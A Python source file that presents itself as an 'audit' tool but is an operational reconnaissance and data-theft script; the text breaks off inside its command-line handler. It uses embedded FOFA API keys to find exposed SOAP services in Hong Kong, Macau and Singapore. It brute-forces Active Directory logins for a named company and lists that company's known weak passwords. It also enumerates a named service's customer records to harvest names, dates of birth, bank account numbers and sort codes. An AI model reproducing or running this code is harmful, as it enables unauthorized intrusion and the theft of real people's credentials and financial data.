#!/usr/bin/env python3
"""
audit.py — 综合侦察 & PII 抽取引擎
部署: scp audit.py config.sh lib/ root@<vps>:/root/audit-scripts/
用法:
  python3 audit.py fofa --region HK       # FOFA 搜索
  python3 audit.py fofa --region HK --probe # 搜索 + 存活探测
  python3 audit.py probe --file targets.txt  # 批量探测
  python3 audit.py brute --target fotocine   # AD 爆破
  python3 audit.py ventureprise --ref-start WS850000 --ref-end WS860000  # PII 抽取
  python3 audit.py ventureprise --ref-file refs.txt  # 从文件读 ref
  python3 audit.py report --days 7         # 查看最近 7 天结果
  python3 audit.py stats                   # 数据库统计
  python3 audit.py daemon                  # 持续运行模式
  python3 audit.py cron --install          # 安装 crontab
"""

import os
import re
import sys
import json
import time
import sqlite3
import hashlib
import argparse
import logging
import subprocess
import urllib.request
import urllib.error
import ssl
import shutil
from datetime import datetime, timezone, timedelta
from pathlib import Path
from xml.etree import ElementTree as ET
from tg_progress import progress, hit, summary as tg_summary

# === 路径 ===
SCRIPT_DIR = Path(os.path.dirname(os.path.abspath(__file__)))
DB_PATH = os.environ.get("AUDIT_DB", str(SCRIPT_DIR / "results.db"))
LOG_DIR = os.environ.get("AUDIT_LOG_DIR", str(SCRIPT_DIR / "logs"))

# === 配置 ===
import random
FOFA_KEYS = ["cha0ns3ffi98txp4uygg6x4ymxltf9rd", "jx4j18r40onbm9tcjdms0wutkcp9qlhz"]
def get_fofa_key():
    return os.environ.get("FOFA_KEY", random.choice(FOFA_KEYS))
FOFA_API = "https://fofoapi.com/api/v1/search/all"
PROXY = os.environ.get("AUDIT_PROXY", "")  # VPS 默认直连，Mac 设 http://127.0.0.1:12334
PROBE_TIMEOUT = int(os.environ.get("PROBE_TIMEOUT", "10"))
PROBE_DELAY = float(os.environ.get("PROBE_DELAY", "0.5"))
BRUTE_DELAY = float(os.environ.get("BRUTE_DELAY", "0.3"))
MAX_CONCURRENT = int(os.environ.get("MAX_CONCURRENT", "5"))

# === 已知凭据 ===
KNOWN_CREDS = {
    "fotocine": {
        "jleung": "123456",
        "gli": "123456",
        "afung": "123456",
        "jwong": "123456",
        "amak": "123456",
    }
}

# === 已知 FOFA 查询模板 ===
FOFA_QUERIES = {
    "hk_asmx": 'country="HK" && body=".asmx" && body="?wsdl" && (body="GetCustomer" || body="GetUser" || body="GetAll" || body="GetMember" || body="GetClient" || body="GetAccount" || body="GetInfo" || body="GetProfile" || body="Search" || body="List" || body="Query" || body="Login" || body="Authenticate" || body="checkLogin" || body="GetData" || body="Retrieve")',
    "hk_svc": 'country="HK" && body=".svc" && body="?wsdl" && (body="Get" || body="Search" || body="Query")',
    "hk_aspnet": 'country="HK" && header="X-AspNet-Version" && body="?wsdl"',
    "hk_soap": 'country="HK" && body="soap:Envelope"',
    "mo_asmx": 'country="MO" && body=".asmx" && body="?wsdl" && (body="Get" || body="Login" || body="Search" || body="List" || body="Query")',
    "mo_svc": 'country="MO" && body=".svc" && body="?wsdl"',
    "mo_aspnet": 'country="MO" && header="X-AspNet-Version" && body="?wsdl"',
    "sg_asmx": 'country="SG" && body=".asmx" && body="?wsdl" && (body="GetCustomer" || body="GetUser" || body="GetAll" || body="GetMember" || body="GetClient" || body="Search" || body="List" || body="Login" || body="checkLogin")',
    "sg_svc": 'country="SG" && body=".svc" && body="?wsdl"',
    "sg_aspnet": 'country="SG" && header="X-AspNet-Version" && body="?wsdl"',
}

# === SSL 上下文（跳过证书验证） ===
SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE

# ============================================================
# 日志
# ============================================================
Path(LOG_DIR).mkdir(parents=True, exist_ok=True)
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.FileHandler(Path(LOG_DIR) / "audit.log"),
        logging.StreamHandler(),
    ],
)
log = logging.getLogger("audit")


# ============================================================
# 数据库
# ============================================================
def get_db():
    db = sqlite3.connect(DB_PATH)
    db.row_factory = sqlite3.Row
    db.execute("PRAGMA journal_mode=WAL")
    db.execute("PRAGMA busy_timeout=5000")
    return db


def init_db():
    db = get_db()
    db.executescript("""
    CREATE TABLE IF NOT EXISTS targets (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        url TEXT UNIQUE NOT NULL,
        ip TEXT,
        port INTEGER,
        country TEXT,
        title TEXT,
        org TEXT,
        service_type TEXT,       -- asmx|svc|wcf|soap|rest
        first_seen TEXT NOT NULL DEFAULT (datetime('now')),
        last_seen TEXT NOT NULL DEFAULT (datetime('now')),
        last_probe TEXT,
        alive INTEGER DEFAULT 0,
        wsdl_size INTEGER,
        ops TEXT,                -- JSON array of operation names
        ops_summary TEXT,        -- human-readable summary
        open_ports TEXT,
        notes TEXT,
        is_pii_sensitive INTEGER DEFAULT 0  -- 含 PII 相关操作
    );

    CREATE TABLE IF NOT EXISTS fofa_searches (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        region TEXT,
        query_type TEXT,
        query_string TEXT,
        result_count INTEGER,
        raw_response TEXT,
        searched_at TEXT NOT NULL DEFAULT (datetime('now'))
    );

    CREATE TABLE IF NOT EXISTS pii_records (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        target_id INTEGER,
        service_url TEXT,
        operation TEXT,
        ref_id TEXT,              -- lead ref / user id
        record_type TEXT,         -- customer|staff|lead|vehicle|bank
        raw_xml TEXT,
        json_data TEXT,           -- parsed JSON
        extracted_at TEXT NOT NULL DEFAULT (datetime('now')),
        UNIQUE(target_id, ref_id, record_type)
    );

    CREATE TABLE IF NOT EXISTS credentials (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        service_url TEXT,
        domain TEXT,
        username TEXT,
        password TEXT,
        valid INTEGER DEFAULT 1,
        full_name TEXT,
        email TEXT,
        job_title TEXT,
        ldap_path TEXT,
        discovered_at TEXT NOT NULL DEFAULT (datetime('now')),
        UNIQUE(service_url, domain, username)
    );

    CREATE TABLE IF NOT EXISTS brute_sessions (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        service_url TEXT,
        domain TEXT,
        userlist TEXT,            -- comma-separated
        passlist TEXT,
        found_count INTEGER DEFAULT 0,
        started_at TEXT NOT NULL DEFAULT (datetime('now')),
        finished_at TEXT
    );

    CREATE TABLE IF NOT EXISTS ventureprise_leads (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        lead_ref TEXT UNIQUE,
        lead_id TEXT,
        first_name TEXT,
        last_name TEXT,
        email TEXT,
        phone TEXT,
        address TEXT,
        postcode TEXT,
        dob TEXT,
        account_no TEXT,
        sort_code TEXT,
        account_name TEXT,
        vehicle_reg TEXT,
        policy_value REAL,
        team_id INTEGER,
        created_date TEXT,
        raw_xml TEXT,
        dvla_data TEXT,
        extracted_at TEXT NOT NULL DEFAULT (datetime('now'))
    );

    CREATE INDEX IF NOT EXISTS idx_targets_country ON targets(country);
    CREATE INDEX IF NOT EXISTS idx_targets_alive ON targets(alive);
    CREATE INDEX IF NOT EXISTS idx_targets_is_pii ON targets(is_pii_sensitive);
    CREATE INDEX IF NOT EXISTS idx_pii_records_type ON pii_records(record_type);
    CREATE INDEX IF NOT EXISTS idx_credentials_valid ON credentials(valid);
    CREATE INDEX IF NOT EXISTS idx_ventureprise_ref ON ventureprise_leads(lead_ref);
    """)
    db.commit()
    db.close()
# HTTP 工具
# ============================================================
def _build_opener(use_proxy=True):
    """构建 opener，正确配置 SSL context（兼容 Python 3.13+）"""
    handlers = []
    if use_proxy and PROXY:
        handlers.append(urllib.request.ProxyHandler({"http": PROXY, "https": PROXY}))
    # SSL context 通过 HTTPSHandler 传递，不通过 open() 的 context 参数
    handlers.append(urllib.request.HTTPSHandler(context=SSL_CTX))
    return urllib.request.build_opener(*handlers)


def http_get(url, headers=None, timeout=PROBE_TIMEOUT, use_proxy=True):
    """HTTP GET with optional proxy, returns (body, status_code) or (None, error)"""
    try:
        opener = _build_opener(use_proxy)
        req = urllib.request.Request(url)
        req.add_header("User-Agent", "Mozilla/5.0 (compatible; AuditBot/1.0)")
        if headers:
            for k, v in headers.items():
                req.add_header(k, v)
        with opener.open(req, timeout=timeout) as resp:
            return resp.read().decode("utf-8", errors="replace"), resp.status
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", errors="replace"), e.code
    except Exception as e:
        return None, str(e)


def soap_call(url, soap_action, body, timeout=PROBE_TIMEOUT, use_proxy=True):
    """SOAP POST call, returns (body, status_code) or (None, error)"""
    headers = {
        "Content-Type": "text/xml; charset=utf-8",
        "SOAPAction": f'"{soap_action}"',
    }
    try:
        opener = _build_opener(use_proxy)
        data = body.encode("utf-8")
        req = urllib.request.Request(url, data=data, headers=headers)
        req.add_header("User-Agent", "Mozilla/5.0 (compatible; AuditBot/1.0)")
        with opener.open(req, timeout=timeout) as resp:
            return resp.read().decode("utf-8", errors="replace"), resp.status
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", errors="replace"), e.code
    except Exception as e:
        return None, str(e)


def extract_wsdl_ops(wsdl_xml):
    """从 WSDL XML 提取操作名列表"""
    ops = set()
    # 1. 从 portType/operation 元素提取（最精确）
    try:
        root = ET.fromstring(wsdl_xml)
        nsmap = {"wsdl": "http://schemas.xmlsoap.org/wsdl/", None: ""}
        for op in root.iter():
            if op.tag.endswith("operation"):
                name = op.get("name", "")
                if name and name[0].isupper():
                    ops.add(name)
    except ET.ParseError:
        pass

    # 2. Regex 后备方案
    if not ops:
        found = set(re.findall(r'name="(\w+)"', wsdl_xml))
        ops = {o for o in found if o[0].isupper()}

    # 3. 过滤内部/基础设施名
    noise = {
        # WSDL 构造
        "Service1Soap", "Service1Soap12", "Service1HttpGet", "Service1HttpPost",
        "Service1", "String", "Int32", "Boolean",
        # SOAP 消息绑定（*SoapIn/*SoapOut 等）
    }
    ops = {o for o in ops if not o.endswith("SoapIn") and not o.endswith("SoapOut")
                       and not o.endswith("HttpGetIn") and not o.endswith("HttpGetOut")
                       and not o.endswith("HttpPostIn") and not o.endswith("HttpPostOut")
                       and not o.endswith("Response") and not o.endswith("Result")}
    ops -= noise
    return sorted(ops)


def detect_pii_sensitive(ops):
    """判断操作列表是否包含 PII 相关操作"""
    pii_keywords = [
        "getuser", "getallusers", "getcustomer", "getclient", "getlead",
        "getmember", "getstaff", "getemployee", "getperson", "getpatient",
        "isuservalid", "checklogin", "authenticate", "validateuser",
        "getdvla", "getvehicle", "getcar",
        "getaccount", "getbank", "getpayment",
        "getcontact", "getemail", "getphone",
        "createlead", "updatecustomer",
    ]
    ops_lower = [o.lower() for o in ops]
    for kw in pii_keywords:
        for op in ops_lower:
            if kw in op:
                return True
    return False


# ============================================================
# FOFA 模块
# ============================================================
def fofa_search(query, page=1, size=50):
    """执行 FOFA 搜索，返回结果列表"""
    import base64
    encoded = base64.b64encode(query.encode()).decode()
    url = f"https://fofoapi.com/api/v1/search/all?key={get_fofa_key()}&qbase64={encoded}&page={page}&size={size}&fields=host,ip,port,title,country,org,protocol,lastupdatetime"

    body, status = http_get(url, use_proxy=False)  # FOFA 直连
    if not body or status != 200:
        log.error(f"FOFA API error: status={status}")
        return []

    try:
        data = json.loads(body)
        if data.get("error"):
            log.error(f"FOFA API error: {data['error']}")
            return []
        return data.get("results", [])
    except json.JSONDecodeError:
        log.error(f"FOFA response parse error: {body[:200]}")
        return []


def fofa_probe_region(region="HK"):
    """对指定区域执行全套 FOFA 搜索 + 存活探测"""
    queries = {
        f"{region.lower()}_asmx": f'country="{region}" && body=".asmx" && body="?wsdl" && (body="GetCustomer" || body="GetUser" || body="GetAll" || body="GetMember" || body="GetClient" || body="GetAccount" || body="GetInfo" || body="GetProfile" || body="Search" || body="List" || body="Query" || body="Login" || body="Authenticate" || body="checkLogin" || body="GetData" || body="Retrieve")',
        f"{region.lower()}_svc": f'country="{region}" && body=".svc" && body="?wsdl" && (body="Get" || body="Search" || body="Query")',
        f"{region.lower()}_aspnet": f'country="{region}" && header="X-AspNet-Version" && body="?wsdl"',
        f"{region.lower()}_soap": f'country="{region}" && body="soap:Envelope"',
    }

    all_targets = set()

    for qtype, query in queries.items():
        log.info(f"FOFA search [{qtype}]: {query[:80]}...")
        progress("FOFA搜索", f"region={region} qtype={qtype}")
        for page in range(1, 4):  # 最多 3 页
            results = fofa_search(query, page=page, size=50)
            if not results:
                break
            for r in results:
                host = r[0] if len(r) > 0 else ""
                ip = r[1] if len(r) > 1 else ""
                port_str = r[2] if len(r) > 2 and r[2] else ""
                # 如果 host 已包含端口，从 host 中剥离
                if ":" in host and not host.startswith("["):
                    host_part, _, host_port = host.rpartition(":")
                    if host_port.isdigit():
                        host = host_part
                        port_str = port_str or host_port
                port = int(port_str) if port_str else 80
                if host and port:
                    all_targets.add((host, ip, port, region if len(r) <= 4 or not r[4] else r[4]))
            log.info(f"  page {page}: {len(results)} results")
            time.sleep(1)

    log.info(f"Total unique targets: {len(all_targets)}")
    progress("FOFA搜索完成", f"region={region}, 去重后 {len(all_targets)} 个目标")
    return list(all_targets)


def probe_target(host, ip, port, country=""):
    """探测单个目标：GET 首页 → 找 asmx/svc 路径 → 尝试 WSDL → 提取操作"""
    result = {
        "host": host, "ip": ip, "port": port, "country": country,
        "url": "", "alive": False, "service_type": "", "title": "",
        "wsdl_size": 0, "ops": [], "ops_summary": "", "is_pii_sensitive": False,
        "error": None,
    }

    protocol = "https" if port == 443 else "http"
    base_url = f"{protocol}://{host}:{port}" if port not in (80, 443) else f"{protocol}://{host}"

    # 1. 探测首页
    body, status = http_get(base_url)
    if not body:
        result["error"] = f"connection failed: {status}"
        return result

    result["alive"] = True
    result["url"] = base_url

    # 提取标题
    m = re.search(r"<title>(.*?)</title>", body, re.IGNORECASE)
    if m:
        result["title"] = m.group(1)[:200]

    # 2. 找 asmx/svc 文件
    asmx_files = list(set(re.findall(r'["\']([^"\']*\.asmx)["\']', body, re.IGNORECASE)))
    svc_files = list(set(re.findall(r'["\']([^"\']*\.svc)["\']', body, re.IGNORECASE)))

    # 也检查目录列表中的 asmx
    asmx_files += list(set(re.findall(r'HREF="([^"]*\.asmx)"', body, re.IGNORECASE)))
    svc_files += list(set(re.findall(r'HREF="([^"]*\.svc)"' , body, re.IGNORECASE)))

    # 常见路径
    candidates = set()
    for f in asmx_files + svc_files:
        if f.startswith("/"):
            candidates.add(f"{protocol}://{host}:{port}{f}" if port not in (80, 443) else f"{protocol}://{host}{f}")
        elif f.startswith("http"):
            candidates.add(f)
        else:
            candidates.add(f"{base_url}/{f}")

    # 没有找到具体文件时，试常见路径
    if not candidates:
        for path in ["/Service1.asmx", "/Service.asmx", "/WebService.asmx",
                     "/WebService1.asmx", "/Service1.svc", "/Service.svc"]:
            candidates.add(f"{base_url}{path}")

    for ws_url in list(candidates)[:5]:  # 最多试 5 个
        # 确定类型
        if ".asmx" in ws_url.lower():
            result["service_type"] = "asmx"
        elif ".svc" in ws_url.lower():
            result["service_type"] = "svc"
        else:
            continue

        # 尝试 WSDL
        if ".asmx" in ws_url.lower():
            wsdl_url = ws_url + "?wsdl"
        elif ".svc" in ws_url.lower():
            wsdl_url = ws_url + "?singleWsdl"
        else:
            continue

        wsdl_body, wsdl_status = http_get(wsdl_url)
        if wsdl_body and wsdl_status == 200 and "<" in wsdl_body:
            result["wsdl_size"] = len(wsdl_body)
            result["ops"] = extract_wsdl_ops(wsdl_body)
            result["ops_summary"] = ", ".join(result["ops"][:20])
            result["is_pii_sensitive"] = detect_pii_sensitive(result["ops"])

            if result["ops"]:
                break

    return result


def save_target_to_db(db, target_result):
    """将探测结果存入数据库"""
    ops_json = json.dumps(target_result.get("ops", []))
    db.execute("""
        INSERT OR REPLACE INTO targets
        (url, ip, port, country, title, service_type, last_probe, alive,
         wsdl_size, ops, ops_summary, is_pii_sensitive)
        VALUES (?, ?, ?, ?, ?, ?, datetime('now'), ?, ?, ?, ?, ?)
    """, (
        target_result.get("url") or f"{target_result['host']}:{target_result['port']}",
        target_result["ip"],
        target_result["port"],
        target_result["country"],
        target_result["title"],
        target_result.get("service_type", ""),
        1 if target_result["alive"] else 0,
        target_result.get("wsdl_size", 0),
        ops_json,
        target_result.get("ops_summary", ""),
        int(target_result.get("is_pii_sensitive", False)),
    ))
    db.commit()


# ============================================================
# AD 爆破模块
# ============================================================
def brute_ad_single(service_url, domain, username, password):
    """单次 AD 凭据验证"""
    url = f"{service_url}/IsUserValid?UserName={username}&Password={password}"
    body, status = http_get(url)
    if body and "true" in body.lower():
        return True, body
    return False, None


def brute_ad_domain(service_url, domain, users, passwords):
    progress("AD爆破开始", f"domain={domain}, users={len(users)}, passes={len(passwords)}")
    """对指定域执行凭据爆破"""
    db = get_db()
    found = {}

    db.execute("""
        INSERT INTO brute_sessions (service_url, domain, userlist, passlist)
        VALUES (?, ?, ?, ?)
    """, (service_url, domain, ",".join(users), f"{len(passwords)} passwords"))
    session_id = db.lastrowid
    db.commit()

    for user in users:
        for password in passwords:
            valid, resp = brute_ad_single(service_url, domain, user, password)
            if valid:
                log.info(f"  VALID: {domain}\\{user}:{password}")
                hit("cred", f"{domain}\\{user}:{password}")
                found[user] = password

                # 顺便获取用户详细信息
                user_info = get_user_detail(service_url, domain, user)

                db.execute("""
                    INSERT OR REPLACE INTO credentials
                    (service_url, domain, username, password, valid, full_name, email, job_title, ldap_path)
                    VALUES (?, ?, ?, ?, 1, ?, ?, ?, ?)
                """, (
                    service_url, domain, user, password,
                    user_info.get("name", ""),
                    user_info.get("email", ""),
                    user_info.get("desc", ""),
                    user_info.get("path", ""),
                ))
                db.commit()

                # 从爆破列表中移除已找到的用户
                break  # 找到一个密码就跳过其他密码
            time.sleep(BRUTE_DELAY)

    db.execute("""
        UPDATE brute_sessions SET found_count=?, finished_at=datetime('now') WHERE id=?
    """, (len(found), session_id))
    db.commit()
    db.close()
def get_user_detail(service_url, domain, username):
    """获取用户详细信息（调用 GetUser）"""
    url = f"{service_url}/GetUser?UserName={username}&domain={domain}"
    body, status = http_get(url)
    if body and "<staff" in body.lower():
        try:
            root = ET.fromstring(body)
            ns = {"ns": "http://intranet.foto/"}
            info = {}
            for field in ["path", "name", "firstname", "lastname", "loginname", "email", "desc", "domain"]:
                el = root.find(f".//ns:{field}", ns)
                if el is None:
                    el = root.find(f".//{field}")
                if el is not None and el.text:
                    info[field] = el.text
            return info
        except Exception:
            pass
    return {}


# ============================================================
# Ventureprise 模块
# ============================================================
VENTUREPRISE_SVC = "http://ws-wp.ventureprise.cloud:80/Service1.asmx"
VENTUREPRISE_NS = "http://tempuri.org/"


def ventureprise_get_lead_by_ref(ref_id):
    """通过 leadRef 获取完整客户记录"""
    body = f"""<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tns="{VENTUREPRISE_NS}">
  <soap:Body>
    <tns:GetLeadByRef>
      <tns:leadRef>{ref_id}</tns:leadRef>
    </tns:GetLeadByRef>
  </soap:Body>
</soap:Envelope>"""

    soap_action = f"{VENTUREPRISE_NS}GetLeadByRef"
    resp_body, status = soap_call(VENTUREPRISE_SVC, soap_action, body)

    if not resp_body or status != 200:
        return None

    result = {"ref": ref_id}
    try:
        root = ET.fromstring(resp_body)
        # 找到 GetLeadByRefResult 元素并解析其子元素
        for el in root.iter():
            tag = el.tag.split("}")[-1] if "}" in el.tag else el.tag
            if tag == "GetLeadByRefResult":
                for child in el:
                    ctag = child.tag.split("}")[-1] if "}" in child.tag else child.tag
                    if child.text and child.text.strip():
                        result[ctag] = child.text.strip()
                    # 处理 xsi:nil="true" 的情况
                    elif not list(child) and not child.text:
                        result[ctag] = None
    except ET.ParseError:
        return None

    # 至少要有几个字段才算成功
    return result if len(result) > 2 else None


def ventureprise_get_dvla(vrn):
    """查询 UK 车辆注册信息"""
    body = f"""<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tns="{VENTUREPRISE_NS}">
  <soap:Body>
    <tns:GetDVLA>
      <tns:VRN>{vrn}</tns:VRN>
    </tns:GetDVLA>
  </soap:Body>
</soap:Envelope>"""

    resp_body, _ = soap_call(VENTUREPRISE_SVC, f"{VENTUREPRISE_NS}GetDVLA", body)
    if not resp_body:
        return None

    # 提取 JSON from GetDVLAResult
    m = re.search(r"<GetDVLAResult>(.*?)</GetDVLAResult>", resp_body, re.DOTALL)
    if m:
        try:
            return json.loads(m.group(1))
        except json.JSONDecodeError:
            return m.group(1)[:500]
    return None


def ventureprise_save_lead(db, lead_data):
    """保存 Ventureprise lead 到数据库"""
    phone = lead_data.get("HomePhone") or lead_data.get("Mobile") or ""
    db.execute("""
        INSERT OR REPLACE INTO ventureprise_leads
        (lead_ref, lead_id, first_name, last_name, email, phone, address, postcode,
         dob, account_no, sort_code, account_name, vehicle_reg, policy_value, team_id, created_date, raw_xml)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    """, (
        lead_data.get("Ref", ""),
        lead_data.get("ID", ""),
        lead_data.get("FirstName", ""),
        lead_data.get("LastName", ""),
        lead_data.get("Email", ""),
        phone,
        lead_data.get("Address", ""),
        lead_data.get("Postcode", ""),
        lead_data.get("DOB") or None,
        lead_data.get("AccountNo", ""),
        lead_data.get("SortCode", ""),
        lead_data.get("NameofAccount", ""),
        lead_data.get("VehicleReg", ""),
        float(lead_data.get("PolicyValue", 0) or 0),
        int(lead_data.get("TeamID", 0) or 0),
        lead_data.get("CreatedDate", ""),
        json.dumps(lead_data),
    ))
    db.commit()


# ============================================================
# 批量扫描
# ============================================================
def batch_probe(targets):
    progress("批量探测开始", f"{len(targets)} 个目标")
    """批量探测目标列表"""
    db = get_db()
    results = []

    for i, (host, ip, port, country) in enumerate(targets):
        log.info(f"[{i+1}/{len(targets)}] Probing {host}:{port}")
        result = probe_target(host, ip, port, country)
        results.append(result)

        if result["alive"] and result["ops"]:
            ops_str = ", ".join(result["ops"][:15])
            pii = "*** PII ***" if result["is_pii_sensitive"] else ""
            log.info(f"  ALIVE: {result['title'][:80]} | ops: {ops_str} {pii}")
        elif result["alive"]:
            log.info(f"  ALIVE: {result['title'][:80]} | no ops found")
        else:
            log.info(f"  DEAD: {result.get('error', 'unknown')}")

        save_target_to_db(db, result)
        time.sleep(PROBE_DELAY)

    db.close()
    try:
        from tg_progress import progress
        progress("批量探测完成", f"{len(results)} 个目标处理完毕, {sum(1 for r in results if r.get("alive"))} 存活")
    except Exception:
        pass
    return results


# ============================================================
# 报告模块
# ============================================================
def show_report(days=7, pii_only=False):
    """显示报告"""
    db = get_db()

    print(f"\n{'='*70}")
    print(f"  AUDIT REPORT — Last {days} days")
    print(f"{'='*70}\n")

    # 目标统计
    targets = db.execute(f"""
        SELECT COUNT(*) as total,
               SUM(alive) as alive,
               SUM(is_pii_sensitive) as pii_sensitive
        FROM targets WHERE last_probe > datetime('now', '-{days} days')
    """).fetchone()

    print(f"Targets probed: {targets['total']} | Alive: {targets['alive']} | PII-sensitive: {targets['pii_sensitive']}")

    # PII 敏感目标
    pii_targets = db.execute(f"""
        SELECT url, title, ops_summary, country, port
        FROM targets
        WHERE is_pii_sensitive = 1 AND last_probe > datetime('now', '-{days} days')
        ORDER BY wsdl_size DESC
    """).fetchall()

    if pii_targets:
        print(f"\n--- PII-Sensitive Targets ({len(pii_targets)}) ---")
        for t in pii_targets:
            print(f"  {t['url']} ({t['country']}:{t['port']})")
            print(f"    {t['title'][:100]}")
            print(f"    Ops: {t['ops_summary'][:150]}")

    # 凭据
    creds = db.execute("""
        SELECT domain, username, password, full_name, email, job_title, discovered_at
        FROM credentials WHERE valid = 1 ORDER BY discovered_at DESC
    """).fetchall()

    if creds:
        print(f"\n--- Valid Credentials ({len(creds)}) ---")
        for c in creds:
            print(f"  {c['domain']}\\{c['username']}:{c['password']} | {c['full_name']} | {c['job_title']} | {c['email']}")

    # Ventureprise leads
    leads = db.execute(f"""
        SELECT COUNT(*) as total,
               COUNT(DISTINCT email) as unique_emails,
               COUNT(DISTINCT phone) as unique_phones,
               SUM(CASE WHEN account_no IS NOT NULL AND account_no != '' THEN 1 ELSE 0 END) as with_bank
        FROM ventureprise_leads
        WHERE extracted_at > datetime('now', '-{days} days')
    """).fetchone()

    if leads and leads['total'] > 0:
        print(f"\n--- Ventureprise Leads ---")
        print(f"  Total: {leads['total']} | Unique emails: {leads['unique_emails']} | Unique phones: {leads['unique_phones']} | With bank: {leads['with_bank']}")

    db.close()


def db_stats():
    """数据库统计"""
    db = get_db()

    print(f"\n{'='*50}")
    print(f"  DATABASE STATS")
    print(f"{'='*50}")

    tables = ["targets", "credentials", "brute_sessions", "ventureprise_leads", "pii_records", "fofa_searches"]
    for table in tables:
        count = db.execute(f"SELECT COUNT(*) as n FROM {table}").fetchone()["n"]
        print(f"  {table}: {count}")

    # 按国家统计
    by_country = db.execute("SELECT country, COUNT(*) as n FROM targets WHERE alive=1 GROUP BY country ORDER BY n DESC").fetchall()
    if by_country:
        print(f"\n  Alive targets by country:")
        for c in by_country:
            print(f"    {c['country'] or 'unknown'}: {c['n']}")

    # 按操作分组的 PII 敏感服务
    pii_ops = db.execute("""
        SELECT ops, COUNT(*) as n FROM targets
        WHERE is_pii_sensitive=1 AND ops != '[]'
        GROUP BY ops ORDER BY n DESC LIMIT 10
    """).fetchall()
    if pii_ops:
        print(f"\n  Top PII-sensitive operation sets:")
        for o in pii_ops:
            print(f"    [{o['n']}x] {o['ops'][:200]}")

    db.close()


def export_json(path):
    """导出所有数据为 JSON"""
    db = get_db()
    dump = {
        "exported_at": datetime.now(timezone.utc).isoformat(),
        "targets": [dict(r) for r in db.execute("SELECT * FROM targets ORDER BY is_pii_sensitive DESC, last_probe DESC").fetchall()],
        "credentials": [dict(r) for r in db.execute("SELECT * FROM credentials WHERE valid=1 ORDER BY discovered_at DESC").fetchall()],
        "ventureprise_leads": [dict(r) for r in db.execute("SELECT * FROM ventureprise_leads ORDER BY extracted_at DESC").fetchall()],
    }
    db.close()
    with open(path, "w") as f:
        json.dump(dump, f, indent=2, default=str, ensure_ascii=False)
    log.info(f"Exported to {path}")
    return path


# ============================================================
# Daemon 模式
# ============================================================
def daemon_loop(regions=None, interval_hours=6):
    """持续运行：定期扫描 + 爆破 + 抽取"""
    regions = regions or ["HK", "MO", "SG"]

    log.info(f"Daemon started. Regions: {regions}, interval: {interval_hours}h")

    while True:
        try:
            for region in regions:
                log.info(f"=== Region: {region} ===")
                targets = fofa_probe_region(region)
                batch_probe(targets)

            # 显示报告
            show_report(days=1)

        except Exception as e:
            log.error(f"Daemon error: {e}", exc_info=True)

        next_run = datetime.now() + timedelta(hours=interval_hours)
        log.info(f"Next run: {next_run.isoformat()}, sleeping {interval_hours}h...")
        time.sleep(interval_hours * 3600)


# ============================================================
# CLI
# ============================================================
def main():
    parser = argparse.ArgumentParser(description="audit.py — 综合侦察 & PII 抽取引擎")
    subparsers = parser.add_subparsers(dest="command", help="Commands")

    # fofa
    fofa_p = subparsers.add_parser("fofa", help="FOFA search & probe")
    fofa_p.add_argument("--region", default="HK", help="Target region (HK, MO, SG, EU, etc.)")
    fofa_p.add_argument("--probe", action="store_true", help="Also probe found targets")
    fofa_p.add_argument("--max-pages", type=int, default=3)

    # probe
    probe_p = subparsers.add_parser("probe", help="Probe targets")
    probe_p.add_argument("--file", help="File with one host:port per line")
    probe_p.add_argument("--host", help="Single host")
    probe_p.add_argument("--port", type=int, default=80)
    probe_p.add_argument("--country", default="?")

    # brute
    brute_p = subparsers.add_parser("brute", help="AD brute force")
    brute_p.add_argument("--target", default="fotocine", help="Target domain (fotocine|westcom|all)")
    brute_p.add_argument("--users-file", help="File with usernames")
    brute_p.add_argument("--passwords-file", help="File with passwords")

    # ventureprise
    vp_p = subparsers.add_parser("ventureprise", help="Ventureprise PII extraction")
    vp_p.add_argument("--ref-start", help="Lead ref start (e.g. WS850000)")
    vp_p.add_argument("--ref-end", help="Lead ref end (e.g. WS860000)")
    vp_p.add_argument("--ref-file", help="File with lead refs")
    vp_p.add_argument("--ref", help="Single lead ref")

    # report
    subparsers.add_parser("report", help="Show daily report").add_argument("--days", type=int, default=7)
    subparsers.add_parser("stats", help="Show database statistics")

    # export
    export_p = subparsers.add_parser("export", help="Export all data")
    export_p.add_argument("--output", help="Output file path")

    # daemon
    daemon_p = subparsers.add_parser("daemon", help="Run in daemon mode")
    daemon_p.add_argument("--regions", nargs="+", default=["HK", "MO", "SG"])
    daemon_p.add_argument("--interval", type=int, default=6, help="Interval in hours")

    # cron
    cron_p = subparsers.add_parser("cron", help="Cron management")
    cron_p.add_argument("--install", action="store_true", help="Install crontab")
    cron_p.add_argument("--remove", action="store_true", help="Remove crontab")

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        return

    init_db()
    db = get_db()

    try:
        if args.command == "fofa":
            targets = fofa_probe_region(args.region)
            for host, ip, port, country in targets:
                print(f"{host}\t{ip}:{port}\t{country}")

            if args.probe:
                log.info(f"Probing {len(targets)} targets...")
                batch_probe(targets)
                show_report(days=1)

        elif args.command == "probe":
            if args.file:
                targets = []
                with open(args.file) as f:
                    for line in f:
                        line = line.strip()
                        if not line or line.startswith("#"):
                            continue
                        parts = line.replace(":", "\t").split("\t")
                        host = parts[0]
                        port = int(parts[1]) if len(parts) > 1 else 80
                        ip = parts[2] if len(parts) > 2 else host
                        country = parts[3] if len(parts) > 3 else "?"
                        targets.append((host, ip, port, country))
                batch_probe(targets)
            elif args.host:
                result = probe_target(args.host, args.host, args.port, args.country)
                save_target_to_db(db, result)
                print(json.dumps(result, indent=2, default=str))

        elif args.command == "brute":
